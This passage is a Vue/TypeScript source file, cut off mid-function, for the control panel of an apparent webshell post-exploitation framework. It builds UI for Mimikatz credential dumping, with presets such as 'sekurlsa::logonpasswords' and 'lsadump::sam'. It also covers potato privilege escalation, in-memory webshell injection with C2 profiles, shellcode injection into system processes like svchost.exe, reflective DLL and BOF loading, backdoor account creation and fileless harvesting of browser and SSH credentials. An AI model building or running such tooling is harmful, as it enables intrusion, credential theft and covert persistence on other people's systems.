<template>
  <div class="pt-wrap">
    <!-- Left Category Tree matching PostExPluginHub.java (with icons on categories + leaves) -->
    <aside class="plugin-tree">
      <div class="tree-head">
        <span>后渗透插件树 ({{ webPlugins.length }})</span>
      </div>
      <div class="tree-search">
        <input v-model="pluginFilter" type="text" placeholder="搜索插件名称 / 关键字..." />
      </div>

      <div class="tree-scroll">
        <div v-for="cat in categorizedTree" :key="cat.title" class="tree-cat">
          <div class="tree-cat-head">
            <DesktopIcons :name="cat.icon" :size="13" />
            <span class="cat-title">{{ cat.title }}</span>
            <span class="cat-count">({{ cat.items.length }})</span>
          </div>
          <div class="tree-leaves">
            <button
              v-for="p in cat.items"
              :key="p.id"
              type="button"
              class="tree-leaf"
              :class="{ active: selectedId === p.id }"
              :title="p.description"
              @click="selectPlugin(p)"
            >
              <DesktopIcons :name="pluginIconOf(p)" :size="13" />
              <span class="leaf-label">{{ p.name }}</span>
            </button>
          </div>
        </div>
        <div v-if="categorizedTree.length === 0" class="empty-msg">未找到匹配插件</div>
      </div>
    </aside>

    <!-- Right Workspace: Desktop JSplitPane (Top specialized form + Persistent Output Console / Table) -->
    <section class="plugin-detail">
      <template v-if="activePlugin">
        <!-- Top Plugin Title Strip -->
        <div class="detail-head">
          <div class="detail-title">
            <DesktopIcons :name="pluginIconOf(activePlugin)" :size="15" />
            <div>
              <h2>{{ activePlugin.name }}</h2>
              <p>{{ activePlugin.description }}</p>
            </div>
          </div>
          <label class="async-chk">
            <input v-model="runAsync" type="checkbox" @change="userTouchedAsync = true" /> 异步后台任务
          </label>
        </div>

        <div v-if="error" class="error-banner" style="margin: 6px 12px 0;">{{ error }}</div>

        <!-- Specialized Compact Desktop Top Panels -->
        <div class="detail-form-panel">
          <!-- 1. Mimikatz (PotatoTool Mimikatz tab + Mimikatz.java parity) -->
          <template v-if="activePlugin.id === 'mimikatz'">
            <div class="compact-row">
              <template v-if="isCSharpPayload">
                <label class="inline-lbl">
                  执行方式
                  <select v-model="formValues.mode">
                    <option value="inproc">进程内反射 (inproc)</option>
                    <option value="spawn">起进程注入 (spawn)</option>
                  </select>
                </label>
              </template>
              <input
                v-model="formValues.command"
                type="text"
                class="mono flex-1"
                placeholder="privilege::debug sekurlsa::logonpasswords exit"
              />
              <button type="button" class="primary" :disabled="running" @click="execPlugin()">
                {{ running ? '执行中...' : '执行' }}
              </button>
              <button v-if="running" type="button" class="sm danger" @click="cancelExecution">停止</button>
            </div>
            <div v-if="isCSharpPayload" class="compact-row" style="margin-top:6px;">
              <label class="inline-lbl">
                令牌通道
                <select v-model="formValues.channel" :disabled="formValues.mode !== 'inproc'">
                  <option value="auto">自动 (auto)</option>
                  <option value="efs">EFSRPC (efs)</option>
                  <option value="spooler">Spooler (spooler)</option>
                  <option value="god">GodPotato (god)</option>
                  <option value="printnotify">PrintNotify</option>
                  <option value="sweetpotato">SweetPotato</option>
                </select>
              </label>
              <label class="inline-chk">
                <input v-model="formValues.lsaFallback" type="checkbox" :disabled="formValues.mode !== 'inproc'" />
                LSA 保护时自动回退 lsadump
              </label>
              <span class="hint-text">
                {{ formValues.mode === 'inproc' ? '内存反射无落地执行，支持令牌通道自动切换' : '通过起子进程注入执行原生 Mimikatz' }}
              </span>
            </div>
            <div class="preset-bar">
              <span class="hint-text">快捷指令:</span>
              <button
                v-for="pre in MIMIKATZ_PRESETS"
                :key="pre.label"
                type="button"
                class="sm"
                @click="formValues.command = pre.cmd"
              >{{ pre.label }}</button>
            </div>
          </template>

          <!-- 2. EvalCode (Desktop 2 sub-tabs: Source vs Binary) -->
          <template v-else-if="activePlugin.id === 'eval_code'">
            <div class="sub-tabs">
              <button type="button" class="sub-tab" :class="{ active: evalTab === 'source' }" @click="evalTab = 'source'; formValues.mode = 'source'">
                源代码动态执行 (Source)
              </button>
              <button type="button" class="sub-tab" :class="{ active: evalTab === 'binary' }" @click="evalTab = 'binary'; formValues.mode = 'binary'">
                预编译字节码 / DLL 加载 (Binary)
              </button>
            </div>

            <template v-if="evalTab === 'source'">
              <div style="border:1px solid var(--border);border-radius:5px;overflow:hidden;">
                <MonacoCodeEditor v-model="formValues.code" :language="evalLang" height="190px" />
              </div>
              <div class="compact-row" style="margin-top:8px;">
                <label class="inline-lbl">
                  Java 版本
                  <select v-model="formValues.javaTarget">
                    <option value="1.6">1.6</option>
                    <option value="1.7">1.7</option>
                    <option value="1.8">1.8</option>
                    <option value="11">11</option>
                    <option value="17">17</option>
                  </select>
                </label>
                <label class="inline-lbl">
                  入口类名
                  <input v-model="formValues.typeName" type="text" class="mono" style="width:150px;" placeholder="CustomClassName" />
                </label>
                <label class="inline-chk"><input v-model="formValues.randomClassName" type="checkbox" /> 随机类名</label>
                <label class="inline-chk"><input v-model="formValues.obfuscation" type="checkbox" /> 混淆/兼容</label>
                <div class="flex-1"></div>
                <button type="button" class="primary" :disabled="running" @click="execPlugin()">
                  {{ running ? '执行中...' : '执行源码' }}
                </button>
              </div>
            </template>

            <template v-else>
              <div class="compact-row">
                <label class="inline-lbl flex-1">
                  字节码/DLL
                  <label class="file-btn">
                    <input type="file" style="display:none;" @change="onPickFile('binaryBase64', $event)" />
                    选择 .class / .dll 文件
                  </label>
                  <span class="badge mono">{{ pickedFileNames.binaryBase64 || '未选择文件' }}</span>
                </label>
                <label class="inline-lbl">
                  入口类名
                  <input v-model="formValues.typeName" type="text" class="mono" style="width:160px;" />
                </label>
                <label class="inline-chk"><input v-model="formValues.obfuscation" type="checkbox" /> 混淆</label>
                <button type="button" class="primary" :disabled="running" @click="execPlugin()">
                  {{ running ? '执行中...' : '加载执行' }}
                </button>
              </div>
            </template>
          </template>

          <!-- 3. PortScan (Desktop compact toolbar + onlyOpen checkbox) -->
          <template v-else-if="activePlugin.id === 'port_scan'">
            <div class="compact-row">
              <label class="inline-lbl" style="min-width:210px;">
                目标 IP/网段
                <input v-model="formValues.ip" type="text" class="mono" placeholder="127.0.0.1 或 192.168.1.0/24" />
              </label>
              <label class="inline-lbl flex-1">
                端口范围
                <input v-model="formValues.ports" type="text" class="mono flex-1" placeholder="22,80,443,445,1433,3306,3389,6379,8080" />
              </label>
              <label class="inline-chk">
                <input v-model="onlyOpenPorts" type="checkbox" /> 仅显示开放端口
              </label>
              <button type="button" class="primary" :disabled="running" @click="execPlugin()">
                {{ running ? '扫描中...' : '开始扫描' }}
              </button>
            </div>
          </template>

          <!-- 4. ZipCompress (Desktop 2-row inputs + 3 direct buttons) -->
          <template v-else-if="activePlugin.id === 'zip_compress'">
            <div class="pair-row">
              <label class="inline-lbl">
                ZIP 归档路径 *
                <input v-model="formValues.targetFile" type="text" class="mono flex-1" placeholder="/tmp/archive.zip" />
              </label>
              <label class="inline-lbl">
                目标目录路径
                <input v-model="formValues.targetDir" type="text" class="mono flex-1" placeholder="/var/www/html" />
              </label>
              <label class="inline-lbl">
                包含通配符
                <input v-model="formValues.wildcard" type="text" class="mono flex-1" placeholder="*" />
              </label>
              <label class="inline-lbl">
                排除通配符
                <input v-model="formValues.blackWildcard" type="text" class="mono flex-1" placeholder="*.log,*.tmp" />
              </label>
            </div>
            <div class="compact-row" style="margin-top:8px;">
              <button type="button" class="primary sm" :disabled="running" @click="execWith({ action: 'compress' })">打包压缩</button>
              <button type="button" class="sm" :disabled="running" @click="execWith({ action: 'decompress' })">解压归档</button>
              <button type="button" class="sm" :disabled="running" @click="execWith({ action: 'getTask' })">查询后台进度</button>
              <button type="button" class="sm danger" :disabled="running" @click="execWith({ action: 'stopTask' })">停止任务</button>
            </div>
          </template>

          <!-- 5. MemoryShell (C# 5-button toolbar vs Java 2 sub-tabs) -->
          <template v-else-if="activePlugin.id === 'memory_shell'">
            <template v-if="isCSharpPayload">
              <div class="pair-row">
                <label class="inline-lbl">
                  内存马类型
                  <select v-model="formValues.shellType" class="flex-1">
                    <option value="CSHARP_AES_BASE64_VirtualPathProvider">CSHARP_AES_BASE64_VirtualPathProvider</option>
                    <option value="CSHARP_AES_BASE64_Route">CSHARP_AES_BASE64_Route</option>
                    <option value="CSHARP_C2_VirtualPathProvider">CSHARP_C2_VirtualPathProvider</option>
                    <option value="CSHARP_C2_Route">CSHARP_C2_Route</option>
                  </select>
                </label>
                <label class="inline-lbl">
                  连接密码 / 密钥
                  <input v-model="formValues.password" type="text" class="mono" style="width:110px;" />
                  <input v-model="formValues.secretKey" type="text" class="mono" style="width:110px;" />
                </label>
                <label class="inline-lbl">
                  卸载 Index / FullName (可选)
                  <input v-model="formValues.targetIndex" type="text" class="mono" style="width:70px;" placeholder="idx" />
                  <input v-model="formValues.targetFullName" type="text" class="mono flex-1" placeholder="Type FullName" />
                </label>
                <label class="inline-lbl">
                  C2 Profile
                  <input v-model="formValues.c2Profile" type="text" class="mono flex-1" placeholder="C2 模式填入" />
                </label>
              </div>
              <div class="compact-row" style="margin-top:8px;">
                <button type="button" class="primary sm" :disabled="running" @click="execWith({ action: 'cs_add_shell' })">注入内存马</button>
                <button type="button" class="sm" :disabled="running" @click="execWith({ action: 'cs_list_shell' })">查看内存马列表</button>
                <button type="button" class="sm danger" :disabled="running" @click="execWith({ action: 'cs_remove_shell' })">卸载选中内存马</button>
                <button type="button" class="sm" :disabled="running" @click="execWith({ action: 'cs_bypass_friendly_url' })">Bypass FriendlyUrlRoute</button>
                <button type="button" class="sm" :disabled="running" @click="execWith({ action: 'cs_bypass_precompiled' })">Bypass PrecompiledApp</button>
              </div>
            </template>

            <template v-else>
              <div class="sub-tabs">
                <button type="button" class="sub-tab" :class="{ active: memTab === 'container' }" @click="memTab = 'container'">
                  Servlet / Filter / Valve 容器注入
                </button>
                <button type="button" class="sub-tab" :class="{ active: memTab === 'agent' }" @click="memTab = 'agent'">
                  Generic JVM Agent 注入
                </button>
              </div>
              <div v-if="memTab === 'container'" class="compact-row">
                <label class="inline-lbl">
                  类型
                  <select v-model="formValues.shellType">
                    <option value="TOMCAT_FILTER_AES_BASE64">TOMCAT_FILTER_AES_BASE64</option>
                    <option value="TOMCAT_VALVE_AES_BASE64">TOMCAT_VALVE_AES_BASE64</option>
                    <option value="TOMCAT_FILTER_AES_BASE64_PROFILE">TOMCAT_FILTER_AES_BASE64_PROFILE</option>
                    <option value="TOMCAT_VALVE_AES_BASE64_PROFILE">TOMCAT_VALVE_AES_BASE64_PROFILE</option>
                  </select>
                </label>
                <label class="inline-lbl">密码 <input v-model="formValues.password" type="text" class="mono" style="width:90px;" /></label>
                <label class="inline-lbl">密钥 <input v-model="formValues.secretKey" type="text" class="mono" style="width:90px;" /></label>
                <label class="inline-lbl">C2Profile <input v-model="formValues.c2Profile" type="text" class="mono" style="width:110px;" placeholder="可选" /></label>
                <button type="button" class="primary" :disabled="running" @click="execWith({ action: 'inject_container' })">注入内存马</button>
              </div>
              <div v-else class="compact-row">
                <button type="button" class="sm" :disabled="running" @click="execWith({ action: 'list_vm' })">枚举 JVM 进程 (list_vm)</button>
                <label class="inline-lbl">PID <input v-model="formValues.pid" type="text" class="mono" style="width:90px;" placeholder="目标 PID" /></label>
                <label class="inline-lbl">C2Profile <input v-model="formValues.c2Profile" type="text" class="mono" style="width:130px;" placeholder="profile 名称" /></label>
                <button type="button" class="primary" :disabled="running" @click="execWith({ action: 'inject_agent' })">Agent 注入</button>
              </div>
            </template>
          </template>

          <!-- 6. Useradd (Desktop horizontal args + Add1 / Add2 buttons) -->
          <template v-else-if="activePlugin.id === 'useradd'">
            <div class="compact-row">
              <label class="inline-lbl flex-1">
                账号密码 (空格分隔)
                <input v-model="formValues.user" type="text" class="mono flex-1" placeholder="svcuser P@ssw0rd123!" />
              </label>
              <button type="button" class="primary sm" :disabled="running" @click="execWith({ mode: 'add1' })">Add1 (useradd.exe)</button>
              <button type="button" class="sm" :disabled="running" @click="execWith({ mode: 'add2' })">Add2 (hunter.exe)</button>
            </div>
          </template>

          <!-- 7. TH_TOOLS (Desktop 2 tabs: 提权命令 + Shellcode 加载器) -->
          <template v-else-if="activePlugin.id === 'th_tools'">
            <div class="compact-row" style="margin-bottom:6px;">
              <label class="inline-lbl">
                提权插件
                <select v-model="formValues.plugin">
                  <option v-for="opt in thPluginOptions" :key="opt" :value="opt">{{ opt }}</option>
                </select>
              </label>
              <div class="sub-tabs" style="margin-bottom:0;border-bottom:none;">
                <button type="button" class="sub-tab" :class="{ active: thTab === 'cmd' }" @click="switchThTab('cmd')">
                  提权命令
                </button>
                <button type="button" class="sub-tab" :class="{ active: thTab === 'shellcode' }" @click="switchThTab('shellcode')">
                  Shellcode 加载器
                </button>
              </div>
              <button v-if="running" type="button" class="sm danger" style="margin-left:auto;" @click="cancelExecution">停止任务</button>
            </div>

            <template v-if="thTab === 'cmd'">
              <div class="compact-row">
                <input v-model="formValues.command" type="text" class="mono flex-1" placeholder="cmd /c whoami" />
                <button type="button" class="primary" :disabled="running" @click="execWith({ action: 'exec_cmd' })">
                  {{ running ? '执行中...' : '执行命令' }}
                </button>
              </div>
              <div class="preset-bar">
                <span class="hint-text">常用命令:</span>
                <button type="button" class="sm" @click="formValues.command = 'cmd /c whoami /all'">whoami /all</button>
                <button type="button" class="sm" @click="formValues.command = 'cmd /c net user'">net user</button>
                <button type="button" class="sm" @click="formValues.command = 'cmd /c tasklist'">tasklist</button>
              </div>
            </template>

            <template v-else>
              <div class="compact-row">
                <label class="inline-lbl flex-1">
                  注入目标 exe
                  <input v-model="formValues.executeFile" list="th-exe-presets" type="text" class="mono flex-1" placeholder="C:\Windows\System32\WerFault.exe" />
                  <datalist id="th-exe-presets">
                    <option value="C:\Windows\System32\WerFault.exe" />
                    <option value="C:\Windows\explorer.exe" />
                    <option value="C:\Windows\System32\svchost.exe" />
                    <option value="C:\Windows\System32\spoolsv.exe" />
                    <option value="C:\Windows\System32\rundll32.exe" />
                    <option value="C:\Windows\System32\notepad.exe" />
                  </datalist>
                </label>
                <label class="file-btn">
                  <input type="file" style="display:none;" @change="onPickFile('payloadBase64', $event)" />
                  选择 Payload / Shellcode / EXE
                </label>
                <span v-if="pickedFileNames.payloadBase64" class="badge mono">{{ pickedFileNames.payloadBase64 }}</span>
                <button v-if="pickedFileNames.payloadBase64" type="button" class="sm" @click="clearPickedFile('payloadBase64')">清除文件</button>
                <button type="button" class="primary" :disabled="running || pendingFileReads > 0" @click="execWith({ action: 'exec_shellcode' })">
                  {{ running ? '注入中...' : '执行注入' }}
                </button>
              </div>
              <div style="margin-top:6px;">
                <textarea v-model="formValues.shellcodeHex" rows="3" class="mono" style="width:100%;" placeholder="填写 Shellcode (Hex，如 fce882...) 或直接通过上方按钮上传 .bin / .exe Payload" />
              </div>
            </template>
          </template>

          <!-- 7b. C# potato_tool (Desktop 4 tabs: 提权命令 / Mimikatz 凭据 / 反射 DLL / BOF) -->
          <template v-else-if="activePlugin.id === 'potato_tool'">
            <div class="sub-tabs" style="display:flex;align-items:center;justify-content:space-between;">
              <div style="display:flex;gap:4px;">
                <button type="button" class="sub-tab" :class="{ active: potatoTab === 'elevate' }" @click="potatoTab = 'elevate'; formValues.action = 'elevate'">
                  提权命令
                </button>
                <button type="button" class="sub-tab" :class="{ active: potatoTab === 'mimikatz' }" @click="potatoTab = 'mimikatz'; formValues.action = 'mimikatz'">
                  Mimikatz 凭据
                </button>
                <button type="button" class="sub-tab" :class="{ active: potatoTab === 'reflect_dll' }" @click="potatoTab = 'reflect_dll'; formValues.action = 'reflect_dll'">
                  反射 DLL
                </button>
                <button type="button" class="sub-tab" :class="{ active: potatoTab === 'bof' }" @click="potatoTab = 'bof'; formValues.action = 'run_bof'">
                  BOF
                </button>
              </div>
              <button v-if="running" type="button" class="sm danger" @click="cancelExecution">停止任务</button>
            </div>

            <!-- Tab 1: 提权命令 -->
            <template v-if="potatoTab === 'elevate'">
              <div class="compact-row">
                <label class="inline-lbl">
                  提权方式
                  <select v-model="formValues.type">
                    <option v-for="opt in pluginFieldOptions('type')" :key="opt" :value="opt">{{ opt }}</option>
                  </select>
                </label>
                <input v-model="formValues.command" type="text" class="mono flex-1" placeholder="cmd /c whoami" />
                <button type="button" class="primary" :disabled="running" @click="execWith({ action: 'elevate' })">
                  {{ running ? '提权中...' : '执行' }}
                </button>
              </div>
              <div class="compact-row" style="margin-top:6px;">
                <label class="inline-lbl">
                  Pipe
                  <select v-model="formValues.pipe">
                    <option v-for="opt in pluginFieldOptions('pipe')" :key="opt" :value="opt">{{ opt }}</option>
                  </select>
                </label>
                <label class="inline-lbl">
                  Method
                  <select v-model="formValues.method">
                    <option v-for="opt in pluginFieldOptions('method')" :key="opt" :value="opt">{{ opt }}</option>
                  </select>
                </label>
                <label class="inline-lbl flex-1">
                  CLSID (SweetPotato)
                  <input v-model="formValues.clsid" type="text" class="mono flex-1" placeholder="4991D34B-80A1-4291-83B6-3328366B9097" />
                </label>
              </div>
              <div class="preset-bar">
                <span class="hint-text">常用验证命令:</span>
                <button type="button" class="sm" @click="formValues.command = 'cmd /c whoami /all'">whoami /all</button>
                <button type="button" class="sm" @click="formValues.command = 'cmd /c net user'">net user</button>
                <button type="button" class="sm" @click="formValues.command = 'cmd /c tasklist'">tasklist</button>
                <span class="hint-text" style="margin-left:auto;">SYSTEM 后将自动标记全局提权上下文</span>
              </div>
            </template>

            <!-- Tab 2: Mimikatz 凭据 -->
            <template v-else-if="potatoTab === 'mimikatz'">
              <div class="compact-row">
                <label class="inline-lbl">
                  执行方式
                  <select v-model="formValues.mzkMode">
                    <option value="inproc">进程内反射 (inproc)</option>
                    <option value="spawn">起进程注入 (spawn)</option>
                  </select>
                </label>
                <input v-model="formValues.mzkCommand" type="text" class="mono flex-1" placeholder="&quot;privilege::debug&quot; &quot;sekurlsa::logonpasswords&quot;" />
                <button type="button" class="primary" :disabled="running" @click="execWith({ action: 'mimikatz' })">
                  {{ running ? '执行中...' : '执行' }}
                </button>
              </div>
              <div class="compact-row" style="margin-top:6px;">
                <label class="inline-lbl">
                  令牌通道
                  <select v-model="formValues.mzkChannel">
                    <option value="auto">自动 (auto)</option>
                    <option value="efs">EfsPotato (efs)</option>
                    <option value="spooler">PrintSpoofer / RPRN (spooler)</option>
                    <option value="god">GodPotato (god)</option>
                    <option value="printnotify">PrintNotify (printnotify)</option>
                    <option value="sweetpotato">SweetPotato (sweetpotato)</option>
                  </select>
                </label>
                <label class="inline-chk">
                  <input v-model="formValues.lsaFallback" type="checkbox" /> LSA 保护时自动回退 lsadump
                </label>
              </div>
              <div class="preset-bar">
                <span class="hint-text">快捷命令:</span>
                <button type="button" class="sm" @click="formValues.mzkCommand = '&quot;privilege::debug&quot; &quot;sekurlsa::logonpasswords&quot; &quot;exit&quot;'">logonpasswords</button>
                <button type="button" class="sm" @click="formValues.mzkCommand = '&quot;privilege::debug&quot; &quot;lsadump::sam&quot; &quot;exit&quot;'">lsadump::sam</button>
                <button type="button" class="sm" @click="formValues.mzkCommand = '&quot;privilege::debug&quot; &quot;lsadump::secrets&quot; &quot;exit&quot;'">lsadump::secrets</button>
              </div>
            </template>

            <!-- Tab 3: 反射 DLL -->
            <template v-else-if="potatoTab === 'reflect_dll'">
              <div class="compact-row">
                <label class="file-btn">
                  <input type="file" accept=".dll" style="display:none;" @change="onPickFile('dllBase64', $event)" />
                  选择本地 DLL
                </label>
                <span class="badge mono">{{ pickedFileNames.dllBase64 || '未选择 .dll 文件' }}</span>
                <button v-if="pickedFileNames.dllBase64" type="button" class="sm" @click="clearPickedFile('dllBase64')">清除文件</button>
                <label class="inline-lbl">
                  加载模式
                  <select v-model="formValues.reflectMode">
                    <option value="native">原生手动映射 (DllMain/导出)</option>
                    <option value="dotnet">.NET 反射加载 (Assembly.Load)</option>
                  </select>
                </label>
              </div>
              <div class="compact-row" style="margin-top:6px;">
                <label class="inline-lbl">
                  导出函数
                  <input v-model="formValues.exportName" type="text" class="mono" style="width:140px;" placeholder="DllMain / Main" />
                </label>
                <label class="inline-lbl flex-1">
                  调用参数
                  <input v-model="formValues.dllArg" type="text" class="mono flex-1" placeholder="传给导出函数或 .NET Main 的参数" />
                </label>
                <button type="button" class="primary" :disabled="running || pendingFileReads > 0" @click="execWith({ action: 'reflect_dll' })">
                  {{ running ? '加载中...' : '加载' }}
                </button>
              </div>
            </template>

            <!-- Tab 4: BOF Loader -->
            <template v-else>
              <div class="compact-row">
                <label class="file-btn">
                  <input type="file" accept=".o,.obj" style="display:none;" @change="onPickFile('bofBase64', $event)" />
                  选择 BOF (.o)
                </label>
                <span class="badge mono">{{ pickedFileNames.bofBase64 || '未选择 .o 文件' }}</span>
                <button v-if="pickedFileNames.bofBase64" type="button" class="sm" @click="clearPickedFile('bofBase64')">清除文件</button>
                <label class="inline-lbl flex-1">
                  BOF 参数
                  <input v-model="formValues.bofArgs" type="text" class="mono flex-1" placeholder="类型:值（s:/w:/i:/h:/b: 空格分隔，或 b64:/hex:/raw:）" />
                </label>
                <button type="button" class="sm" :disabled="running" @click="execWith({ action: 'init_bof' })">
                  初始化 BofLoader
                </button>
                <button type="button" class="primary" :disabled="running || pendingFileReads > 0" @click="execWith({ action: 'run_bof' })">
                  {{ running ? '执行中...' : '执行 BOF' }}
                </button>
              </div>
              <div class="preset-bar">
                <span class="hint-text">按需加载：首次执行自动 include BofLoader.dll；参数类型支持 s(UTF8) / w(UTF16) / i(int32) / h(int16) / b(hex)</span>
              </div>
            </template>
          </template>

          <!-- 8. NewCmd (Quick buttons for info1/info2) -->
          <template v-else-if="activePlugin.id === 'new_cmd'">
            <div class="compact-row">
              <span class="hint-text" style="flex:1;">无落地运行 Pillager / Hunter 快速收集浏览器凭据、WiFi 口令、SSH 密钥、数据库配置与进程环境信息</span>
              <button type="button" class="primary sm" :disabled="running" @click="execWith({ mode: 'info1' })">收集凭据 (Pillager info1)</button>
              <button type="button" class="sm" :disabled="running" @click="execWith({ mode: 'info2' })">收集配置 (Hunter info2)</button>
            </div>
          </template>

          <!-- 9. Generic clean layout for ExecuteAssembly / ShellcodeLoader / ClassLoader / AVScan / PolicyProbe / MemCredScan -->
          <template v-else>
            <div class="generic-grid">
              <div
                v-for="f in activePlugin.fields"
                :key="f.name"
                class="g-field"
                :class="{ full: f.type === 'textarea' || f.type === 'code' || f.type === 'file_base64' || (activePlugin.fields.length % 2 === 1 && f === activePlugin.fields[0]) }"
              >
                <label>{{ f.label }} <span v-if="f.required" class="req">*</span></label>
                <MonacoCodeEditor
                  v-if="f.type === 'code'"
                  v-model="formValues[f.name]"
                  :language="f.language || 'plaintext'"
                  height="170px"
                />
                <textarea v-else-if="f.type === 'textarea'" v-model="formValues[f.name]" rows="4" class="mono" :placeholder="f.placeholder" />
                <select v-else-if="f.type === 'select'" v-model="formValues[f.name]">
                  <option v-for="opt in f.options || []" :key="opt" :value="opt">{{ opt }}</option>
                </select>
                <label v-else-if="f.type === 'boolean'" class="inline-chk">
                  <input v-model="formValues[f.name]" type="checkbox" /> 启用
                </label>
                <div v-else-if="f.type === 'file_base64'" class="file-row">
                  <label class="file-btn">
                    <input type="file" style="display:none;" @change="onPickFile(f.name, $event)" />
                    选择文件 (.class / .dll / .exe / .bin)
                  </label>
                  <span class="badge mono">{{ pickedFileNames[f.name] || '未选择文件' }}</span>
                </div>
                <input v-else-if="f.type === 'number'" v-model.number="formValues[f.name]" type="number" class="mono" />
                <input v-else v-model="formValues[f.name]" type="text" class="mono" :placeholder="f.placeholder" />
              </div>
            </div>
            <div class="compact-row" style="margin-top:8px;justify-content:flex-end;">
              <button type="button" class="primary" :disabled="running" @click="execPlugin()">
                <DesktopIcons name="interact" :size="13" />
                {{ running ? '执行中...' : '执行插件' }}
              </button>
            </div>
          </template>
        </div>

        <!-- Persistent Full-Height Split Console / PortScan Table (Always Visible!) -->
        <div class="console-pane">
          <div class="console-head">
            <div style="display:flex;align-items:center;gap:8px;">
              <strong style="font-size:12px;">输出 (Output)</strong>
              <span v-if="running && activeTaskId" class="badge accent mono">
                {{ activeTaskStatus }} {{ activeTaskProgress }}%
              </span>
              <span v-if="running && activeTaskMessage" class="hint-text mono" style="max-width:440px;overflow:hidden;text-overflow:ellipsis;white-space:nowrap;">
                {{ activeTaskMessage }}
              </span>
              <span v-if="lastElapsedMs !== null" class="badge ok mono">{{ lastElapsedMs }} ms</span>
              <span v-if="activePlugin.id === 'port_scan' && portScanRows.length > 0" class="badge mono">
                匹配端口: {{ displayedPortRows.length }}
              </span>
            </div>
            <div style="display:flex;gap:6px;">
              <button v-if="running" type="button" class="sm danger" @click="cancelExecution">停止任务</button>
              <button v-if="typeof result?.imageBase64 === 'string' && result.imageBase64" type="button" class="sm" @click="downloadScreenshot">下载截图</button>
              <button v-if="consoleText" type="button" class="sm" @click="copyOutput">复制结果</button>
              <button type="button" class="sm" @click="result = null">清空</button>
            </div>
          </div>

          <!-- PortScan structured DataView table -->
          <div v-if="activePlugin.id === 'port_scan' && (displayedPortRows.length > 0 || result)" class="table-wrapper" style="flex:1;min-height:0;">
            <table class="data-table">
              <thead>
                <tr><th>IP 地址</th><th>端口</th><th>状态</th></tr>
              </thead>
              <tbody>
                <tr v-for="(op, idx) in displayedPortRows" :key="idx">
                  <td class="mono">{{ op.ip }}</td>
                  <td class="mono">{{ op.port }}</td>
                  <td>
                    <span class="badge" :class="String(op.status).toUpperCase().includes('OPEN') ? 'ok' : ''">
                      {{ op.status }}
                    </span>
                  </td>
                </tr>
                <tr v-if="displayedPortRows.length === 0">
                  <td colspan="3" class="empty-td">{{ running ? '端口探测中...' : '暂无开放端口记录' }}</td>
                </tr>
              </tbody>
            </table>
          </div>

          <!-- Always-mounted dark output console (+ optional image preview for Screen) -->
          <div v-if="typeof result?.imageBase64 === 'string' && result.imageBase64" class="img-preview-pane">
            <img :src="'data:image/png;base64,' + result.imageBase64" alt="Remote Screen Capture" style="max-width:100%;height:auto;border:1px solid var(--border);" />
          </div>
          <pre v-else class="dark-console mono">{{ consoleText || '等待执行——点击上方操作按钮，插件实时返回将在此输出...' }}</pre>
        </div>
      </template>

      <div v-else class="empty-msg">请在左侧插件树中选择一个后渗透插件</div>
    </section>
  </div>
</template>

<script setup lang="ts">
import { computed, onMounted, onUnmounted, reactive, ref, watch } from 'vue';
import { apiRequest } from '../api/client';
import DesktopIcons from './DesktopIcons.vue';
import MonacoCodeEditor from './MonacoCodeEditor.vue';
import type { PluginField, WebPluginMeta } from '../types';

const props = defineProps<{ shellId: string; payload?: string }>();

const MIMIKATZ_PRESETS = [
  { label: 'logonpasswords', cmd: 'privilege::debug sekurlsa::logonpasswords exit' },
  { label: 'lsadump::sam', cmd: 'privilege::debug token::elevate lsadump::sam exit' },
  { label: 'lsadump::secrets', cmd: 'privilege::debug token::elevate lsadump::secrets exit' },
  { label: 'lsadump::cache', cmd: 'privilege::debug token::elevate lsadump::cache exit' },
  { label: 'kerberos::list', cmd: 'privilege::debug kerberos::list exit' }
];

const webPlugins = ref<WebPluginMeta[]>([]);
const pluginFilter = ref('');
const selectedId = ref('');
const activePlugin = ref<WebPluginMeta | null>(null);
// eslint-disable-next-line @typescript-eslint/no-explicit-any
const formValues = reactive<Record<string, any>>({});
const pickedFileNames = reactive<Record<string, string>>({});
const evalTab = ref<'source' | 'binary'>('source');
const memTab = ref<'container' | 'agent'>('container');
const thTab = ref<'cmd' | 'shellcode'>('cmd');
const potatoTab = ref<'elevate' | 'mimikatz' | 'reflect_dll' | 'bof'>('elevate');
const onlyOpenPorts = ref(true);
const runAsync = ref(false);
const userTouchedAsync = ref(false);
const running = ref(false);
const activeTaskId = ref('');
const activeTaskStatus = ref('');
const activeTaskProgress = ref(0);
const activeTaskMessage = ref('');
const activeTaskPluginId = ref('');
const error = ref('');
const result = ref<Record<string, unknown> | null>(null);
let taskPollTimer: number | null = null;
let syncAbortCtrl: AbortController | null = null;

// Exact desktop PostExPluginHub.CATEGORY_ORDER
const CATEGORY_ORDER: Array<{ key: string; title: string; icon: string }> = [
  { key: 'terminal', title: '终端', icon: 'terminal' },
  { key: 'privilege', title: '权限提升', icon: 'attack' },
  { key: 'credential', title: '凭证账号', icon: 'user' },
  { key: 'memshell', title: '内存持久化', icon: 'postex' },
  { key: 'network', title: '网络代理', icon: 'netstat' },
  { key: 'code', title: '代码执行', icon: 'cmd' },
  { key: 'app', title: '应用利用', icon: 'plugin' },
  { key: 'recon', title: '侦察识别', icon: 'scan' },
  { key: 'other', title: '其它', icon: 'file' }
];

const isCSharpPayload = computed(() => (props.payload || '').toLowerCase().includes('csharp'));

const evalLang = computed(() => {
  const p = (props.payload || '').toLowerCase();
  if (p.includes('csharp') || p.includes('netcore')) return 'csharp';
  if (p.includes('php')) return 'php';
  return 'java';
});

function categoryKeyOf(p: WebPluginMeta): string {
  const c = (p.category || '').toLowerCase();
  if (c === 'execution' || c === 'code') return 'code';
  if (c === 'file') return 'other';
  if (c === 'terminal' || c === 'memshell' || c === 'network' || c === 'privilege'
      || c === 'credential' || c === 'app' || c === 'recon') {
    return c;
  }
  return 'other';
}

function pluginIconOf(p: WebPluginMeta): string {
  switch (p.id) {
    case 'eval_code':
    case 'class_loader':
    case 'jar_loader':
    case 'execute_assembly':
    case 'shellcode_loader': return 'cmd';
    case 'memory_shell':
    case 'meterpreter':
    case 'servlet_manage': return 'postex';
    case 'port_scan':
    case 'av_scan':
    case 'screen':
    case 'p_ps': return 'scan';
    case 'zip_compress':
    case 'policy_probe':
    case 'memcred_scan':
    case 'filter_shell':
    case 'p_super_server': return 'file';
    case 'mimikatz':
    case 'useradd':
    case 'sharpweb':
    case 'list_machine_key': return 'user';
    case 'th_tools':
    case 'potato_tool':
    case 'petit_potam':
    case 'bypass_disable_functions':
    case 'bypass_open_basedir': return 'attack';
    case 'new_cmd': return 'terminal';
    default: return 'plugin';
  }
}

const categorizedTree = computed(() => {
  const q = pluginFilter.value.trim().toLowerCase();
